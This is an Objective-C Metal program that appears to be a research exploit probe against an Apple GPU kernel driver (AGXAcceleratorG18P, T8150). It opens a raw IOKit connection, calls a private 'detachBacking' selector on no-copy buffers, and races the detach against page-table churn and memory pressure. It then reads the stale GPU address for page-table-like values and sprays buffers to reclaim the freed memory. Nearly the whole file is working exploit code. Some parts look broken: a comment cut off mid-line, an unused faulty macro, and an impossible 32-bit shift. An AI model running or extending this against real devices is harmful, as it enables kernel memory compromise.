// MTL4_DETACH — swarm-56 §5.1 decisive experiment, MTL4 oracle edition (T8150).
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <sys/mman.h>
#include <stdatomic.h>
#include <stdarg.h>

static FILE* lf;
static void logline(const char* fmt,...){char b[2048];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof b,fmt,ap);va_end(ap);fprintf(stderr,"%s",b);if(lf){fprintf(lf,"%s",b);fflush(lf);}}
static uint64_t readRecoveryCount(void){
    io_service_t acc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!acc) return 0;
    uint64_t rc=0;
    CFTypeRef ref=IORegistryEntryCreateCFProperty(acc,CFSTR("PerformanceStatistics"),kCFAllocatorDefault,0);
    if(ref&&CFGetTypeID(ref)==CFDictionaryGetTypeID()){
        CFNumberRef n=(CFNumberRef)CFDictionaryGetValue((CFDictionaryRef)ref,CFSTR("recoveryCount"));
        if(n) CFNumberGetValue(n,kCFNumberSInt64Type,&rc);
        CFRelease(ref);
    }
    IOObjectRelease(acc);
    return rc;
}
static io_connect_t gRaw=0;
static uint32_t mkRes(uint64_t* gvaOut,uint64_t* cpuOut){
    uint8_t rIn[0x100]={0};
    const uint8_t bb[]={0,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn,bb,sizeof(bb));
    uint64_t sz=0x40000;
    *(uint64_t*)(rIn+0x28)=sz; *(uint64_t*)(rIn+0x38)=sz;
    *(uint64_t*)(rIn+0x40)=sz; *(uint64_t*)(rIn+0x48)=sz;
    uint8_t rOut[0x200]={0}; size_t os=0x200;
    kern_return_t kr=IOConnectCallMethod(gRaw,8,NULL,0,rIn,0x100,NULL,NULL,rOut,&os);
    *gvaOut=*(uint64_t*)rOut; *cpuOut=*(uint64_t*)(rOut+8);
    uint32_t rid=*(uint32_t*)(rOut+0x24);
    logline("mkRes kr=%#x gva=%#llx cpu=%#llx rid=%u\n",kr,(unsigned long long)*gvaOut,(unsigned long long)*cpuOut,rid);
    return rid;
}

    static int parseTagMs(const char* t){const char* p=strchr(t,'=');return p?(int)atoi(p+1):0;}
    #define CLASSIFY2DEF(tag) do{ \
        uint32_t* dp=(uint32_t*)out.contents; int hh=0,zz=0,ss=0,oo=0; \
        for(NSUInteger i3=0;i3<N;i3++){uint32_t v3=dp[i3]; \
            if(v3==(CA|i3))hh++; else if(v3==0)zz++; \
            else if((v3&0xffff0000u)==0x51510000u)ss++; else oo++;} \
        if(hh==0&&zz==(int)N&&firstZero<0)firstZero=parseTagMs(tag); \
        if(ss>0&&firstSpray<0){firstSpray=parseTagMs(tag);} \
        logline("%s hit=%d zero=%d spraytag=%d other=%d w0=%08x\n",(tag),hh,zz,ss,oo,dp[0]); \
    }while(0)
int main(void){@autoreleasepool{
    NSString* docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"mtl4_detach.log"] UTF8String],"w");
    logline("MTL4_DETACH begin - swarm 5.1 decisive experiment on T8150\n");
    uint64_t rec0=readRecoveryCount();
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    if(!dev){logline("no dev\n");fclose(lf);return 1;}
    // raw connection FIRST (before Metal pool builds up: keep arena quiet)
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc||IOServiceOpen(svc,mach_task_self(),1,&gRaw)!=KERN_SUCCESS){logline("openRaw fail\n");fclose(lf);return 2;}
    if(svc)IOObjectRelease(svc);
    const NSUInteger N=64;
    __block int deallocFired=0; const size_t BYTES=N*4;
    const uint32_t CA=0x11110000u, CB=0x22220000u, CC=0xAAAA0000u;

    // pipeline via classic API
    id<MTLCommandQueue> cq=[dev newCommandQueue];
    NSString* src=@"#include <metal_stdlib>\nusing namespace metal;\n"
      "kernel void rd(device const uint* p[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=p[g];}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
    if(!lib){logline("lib err: %s\n",err.localizedDescription.UTF8String);return 3;}
    id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
    if(!pso){logline("pso err\n");return 3;}

    // MTL4 objects
    MTL4CommandQueueDescriptor* qd=[[MTL4CommandQueueDescriptor alloc] init];
    id<MTL4CommandQueue> m4q=[dev newMTL4CommandQueueWithDescriptor:qd error:&err];
    if(!m4q){logline("MTL4 queue err: %s\n",err.localizedDescription.UTF8String);return 4;}
    MTL4CommandAllocatorDescriptor* ald=[[MTL4CommandAllocatorDescriptor alloc] init];
    id<MTL4CommandAllocator> alloc=[dev newCommandAllocatorWithDescriptor:ald error:&err];
    if(!alloc){logline("allocator err: %s\n",err.localizedDescription.UTF8String);return 5;}
    MTL4ArgumentTableDescriptor* ad=[[MTL4ArgumentTableDescriptor alloc] init];
    ad.maxBufferBindCount=4;
    id<MTL4ArgumentTable> at=[dev newArgumentTableWithDescriptor:ad error:&err];
    if(!at){logline("argtable err: %s\n",err.localizedDescription.UTF8String);return 5;}

    // buffers
    id<MTLBuffer> v0=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared]; // classic-owned ctrl
    id<MTLBuffer> out=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)v0.contents)[i]=CC|i;
    MTLGPUAddress v0g=[v0 gpuAddress];
    logline("ctrl v0 gpuAddress=%#llx\n",(unsigned long long)v0g);

    // simpler explicit helper (block above kept only for structure reference)
    #define FIRE(addr, tag) do{ \
        [at setAddress:(addr) atIndex:0]; \
        [at setAddress:(MTLGPUAddress)[out contents] atIndex:0]; \
    }while(0)
    // The setAddress for output: bind out's gpuAddress. Implement concretely:
    MTLGPUAddress outG=[out gpuAddress];
    #define FIRE2(addr) do{ \
        [at setAddress:(addr) atIndex:0]; \
        [at setAddress:outG atIndex:1]; \
        memset(out.contents,0,BYTES); \
        id<MTL4CommandBuffer> cb2=[dev newCommandBuffer]; \
        [cb2 beginCommandBufferWithAllocator:alloc]; \
        { \
            id<MTL4ComputeCommandEncoder> en2=[cb2 computeCommandEncoder]; \
            [en2 setComputePipelineState:pso]; \
            [en2 setArgumentTable:at]; \
            [en2 dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)]; \
            [en2 endEncoding]; \
        } \
        [cb2 endCommandBuffer]; \
        [m4q commit:&cb2 count:1 options:nil]; \
        for(int w=0;w<5000;w++){ if(((volatile uint32_t*)out.contents)[0]!=0) break; usleep(10);} \
        usleep(500); \
    }while(0)
    #define CLASSIFY(tag,canexp) do{ \
        uint32_t* dp=(uint32_t*)out.contents; int hh=0,zz=0,oo=0; \
        for(NSUInteger i2=0;i2<N;i2++){uint32_t v2=dp[i2]; \
            if(v2==((canexp)|i2))hh++; else if(v2==0)zz++; else oo++;} \
        logline("%s hit=%d zero=%d other=%d w0=%08x w1=%08x\n",(tag),hh,zz,oo,dp[0],dp[1]); \
    }while(0)

    // E1 calibration: classic-owned buffer via MTL4 setAddress (v0's own gpuAddress)
    // (setResource path needs MTLResourceID; setAddress is the primitive we care about)

    // E-calib: GPU-touch v0 and out ONCE via classic encoder (report 5    // N1: bytesNoCopy victim (type 0x80 + IOGPUSysMemory backing = detach-eligible)
    const NSUInteger NSZ=64; const size_t NB=NSZ*4;
    void* origMem=malloc(NB);
    memset(origMem,0, NB);
    for(NSUInteger i=0;i<NSZ;i++)((uint32_t*)origMem)[i]=CA|i;
    __block id<MTLBuffer> nv=[dev newBufferWithBytesNoCopy:origMem length:NB
                              options:MTLResourceStorageModeShared
                              deallocator:^(void* p,size_t l){(void)p;(void)l;
                                  deallocFired=1; logline("deallocator fired\n");}];
    MTLGPUAddress nvG=[nv gpuAddress];
    logline("N1 bytesNoCopy victim gpuAddress=%#llx\n",(unsigned long long)nvG);
    // GPU-touch-first: classic compute read through normal binding (builds GMMU entry)
    {id<MTLCommandBuffer> cb=[cq commandBuffer];
     id<MTLComputeCommandEncoder> te=[cb computeCommandEncoder];
     [te setComputePipelineState:pso];
     [te setBuffer:nv offset:0 atIndex:0];
     [te setBuffer:out offset:0 atIndex:1];
     [te dispatchThreads:MTLSizeMake(NSZ,1,1) threadsPerThreadgroup:MTLSizeMake(NSZ,1,1)];
     [te endEncoding]; [cb commit]; [cb waitUntilCompleted];}
    memset(out.contents,0,NB);
    CLASSIFY("N1 classic touch",CA);
    // MTL4 raw read gate
    FIRE2(nvG); CLASSIFY("N1 raw read gate",CA);
    // N2: Metal-level detachBacking (private selector, no userspace pre-checks per CVE doc)
    SEL dbSel=NSSelectorFromString(@"detachBacking");
    BOOL responds=[nv respondsToSelector:dbSel];
    logline("N2 detachBacking responds=%d\n",(int)responds);
    if(responds){
        [nv performSelector:dbSel];
        logline("N2 detachBacking performed\n");
    }
    // N3R: RACE CYCLES — detach + concurrent PT churn inside the live window.
    // Repeat R rounds: each round re-arms a fresh noCopy victim (replace_backing
    // style not needed; just allocate new noCopy buffer), detach it, then churn
    // 16KB-page table allocations on a background thread while the main thread
    // raw-reads the stale VA every 5ms for 300ms (covers the 100-250ms teardown).
    static _Atomic(int) churnRun=0;
    dispatch_queue_t chq=dispatch_queue_create("pt.churn",DISPATCH_QUEUE_CONCURRENT);
    void (^churnBlock)(void)=^{
        while(atomic_load_explicit(&churnRun,memory_order_relaxed)){
            size_t CH=4UL<<20;
            uint8_t* base=(uint8_t*)mmap(NULL,CH,PROT_NONE,MAP_PRIVATE|MAP_ANON|MAP_NORESERVE,-1,0);
            if(base==MAP_FAILED) break;
            for(size_t blk=0; blk<CH; blk+=16384){
                if(mprotect(base+blk,16384,PROT_READ|PROT_WRITE)!=0) continue;
                base[blk]=(uint8_t)blk;  // fault in: allocates a leaf PT page
            }
            munmap(base,CH);
        }
    };
    // pressure floor: slow background 300MB (jetsam-safe) before racing
    NSMutableArray* pgs=[NSMutableArray array];
    for(int i=0;i<38;i++){ // 38 x 8MB = 304MB
        void* m=mmap(NULL,8<<20,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANON|MAP_NORESERVE,-1,0);
        if(m==MAP_FAILED) break;
        memset(m,0x5a,8<<20);
        [pgs addObject:[NSValue valueWithPointer:m]];
    }
    logline("PRES pressure applied %luMB (system-level memory squeeze)\n",(unsigned long)(pgs.count*8));
    usleep(500000); // let system react
    const int R=8;
    int pteTotal=0, magicTotal=0, zeroTotal=0;
    for(int r=0;r<R;r++){
        // fresh victim each round
        void* mem=malloc(NB);
        memset(mem,0,NB);
        for(NSUInteger i=0;i<N;i++)((uint32_t*)mem)[i]=CA|i;
        id<MTLBuffer> rv=[dev newBufferWithBytesNoCopy:mem length:NB
                             options:MTLResourceStorageModeShared deallocator:^(void* p,size_t l){free(p);(void)l;}];
        MTLGPUAddress rvG=[rv gpuAddress];
        // GPU-touch-first (build entry)
        {id<MTLCommandBuffer> cb=[cq commandBuffer];
         id<MTLComputeCommandEncoder> te=[cb computeCommandEncoder];
         [te setComputePipelineState:pso];
         [te setBuffer:rv offset:0 atIndex:0];
         [te setBuffer:out offset:0 atIndex:1];
         [te dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)];
         [te endEncoding]; [cb commit]; [cb waitUntilCompleted];}
        FIRE2(rvG);
        {uint32_t* dp=(uint32_t*)out.contents; if(dp[0]!=(CA|0)){logline("R%d GATE FAIL pre-detach w0=%08x\n",r,dp[0]);rv=nil;continue;}}
        // launch churn + detach + tight reads
        atomic_store_explicit(&churnRun,1,memory_order_relaxed);
        dispatch_async(chq,churnBlock);
        dispatch_async(chq,churnBlock);  // two churn threads
        SEL dbs=NSSelectorFromString(@"detachBacking");
        [rv performSelector:dbs];
        int pteHere=0,magicHere=0,zeroHere=0,otherHere=0;
        for(int t=0;t<60;t++){
            usleep(5000);
            FIRE2(rvG);
            uint32_t* dp=(uint32_t*)out.contents;
            int mh=0,zh=0,ph=0,oh=0;
            for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
                if(v==(CA|i))mh++;
                else if(v==0)zh++;
                else oh++;
            }
            // strict PTE-like: low bits 0b11 (valid|readable), high 16 bits zero-ish
            for(NSUInteger i=0;i<N;i++){uint32_t v=dp[i];
                if(v!=(CA|i)&&v!=0){ if((v&0x3)==3 && ((v>>32)&0xffffffff)==0 ) ph++; }
                break; // uint32 loop var is 32-bit; use only dp[0..]
            }
            if(mh==(int)N)magicHere++;
            else if(zh==(int)N)zeroHere++;
            else if(ph>0){pteHere++;
                logline("R%d t=%dms PTE-LIKE ph=%d mh=%d zh=%d oh=%d w0=%08x w1=%08x w2=%08x\n",
                        r,(t+1)*5,ph,mh,zh,oh,dp[0],dp[1],dp[2]);}
            else{otherHere++;
                logline("R%d t=%dms OTHER mh=%d zh=%d oh=%d w0=%08x w1=%08x w2=%08x w3=%08x\n",
                        r,(t+1)*5,mh,zh,oh,dp[0],dp[1],dp[2],dp[3]);}
        }
        atomic_store_explicit(&churnRun,0,memory_order_relaxed);
        usleep(20000);
        pteTotal+=pteHere; magicTotal+=magicHere; zeroTotal+=zeroHere;
        logline("R%d SUMMARY magic=%d zero=%d pte=%d other=%d va=%#llx\n",
                r,magicHere,zeroHere,pteHere,otherHere,(unsigned long long)rvG);
        rv=nil;
        uint64_t r2=readRecoveryCount();
        if(r2!=rec0){logline("R%d ABORT recDelta=%lld\n",r,(long long)(r2-rec0));break;}
    }
    logline("N3R TOTAL rounds=%d magic=%d zero=%d PTELIKE=%d\n",R,magicTotal,zeroTotal,pteTotal);
    // N4: spray 64 same-size and watch for content change on stale VA
    id<MTLBuffer> stage2=[dev newBufferWithLength:NB options:MTLResourceStorageModeShared];
    NSMutableArray* spray2=[NSMutableArray array];
    int firstChg=-1;
    for(int k2=0;k2<64;k2++){
        id<MTLBuffer> S2=[dev newBufferWithLength:NB options:MTLResourceStorageModePrivate];
        if(!S2) break;
        uint32_t tag=0x51510000u|(uint32_t)k2;
        for(NSUInteger i=0;i<NSZ;i++)((uint32_t*)stage2.contents)[i]=tag|i;
        {id<MTLCommandBuffer> cb=[cq commandBuffer];
         id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
         [be copyFromBuffer:stage2 sourceOffset:0 toBuffer:S2 destinationOffset:0 size:NB];
         [be endEncoding];[cb commit];[cb waitUntilCompleted];}
        [spray2 addObject:S2];
        if(k2%8==7){
            memset(out.contents,0,NB); FIRE2(nvG);
            uint32_t* dp=(uint32_t*)out.contents;
            int hit=0,zz=0,ss=0;
            for(NSUInteger i=0;i<NSZ;i++){uint32_t v=dp[i];
                if(v==(CA|i))hit++; else if(v==0)zz++; else if((v&0xffff0000u)==0x51510000u)ss++;}
            logline("N4 spray=%d hit=%d zero=%d spraytag=%d w0=%08x\n",(k2+1),hit,zz,ss,dp[0]);
            if(hit!=(int)NSZ&&firstChg<0){firstChg=k2+1;
                logline("★ N4 content CHANGED at spray=%d — old VA now resolves elsewhere\n",k2+1);}
        }
    }
    logline("N4 SUMMARY firstChg=%d deallocFired=%d\n",firstChg,(int)deallocFired);
    [spray2 removeAllObjects];
    // N5: free the Metal object entirely; sample again
    @autoreleasepool{ nv=nil; }
    {const int tms[]={10,100,500,1000,2000};
     for(int i=0;i<5;i++){
        usleep(tms[i]*1000);
        char tg[48]; snprintf(tg,sizeof tg,"N5 +%dms",tms[i]);
        FIRE2(nvG); CLASSIFY(tg,CA);
     }}
    uint64_t afterRec=readRecoveryCount();
    logline("N5 after full release: recovery delta=%lld\n",(long long)(afterRec-rec0));
        uint64_t recZ=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)recZ,(long long)(recZ-rec0));
    IOServiceClose(gRaw);
    fclose(lf);
    return 0;
}}
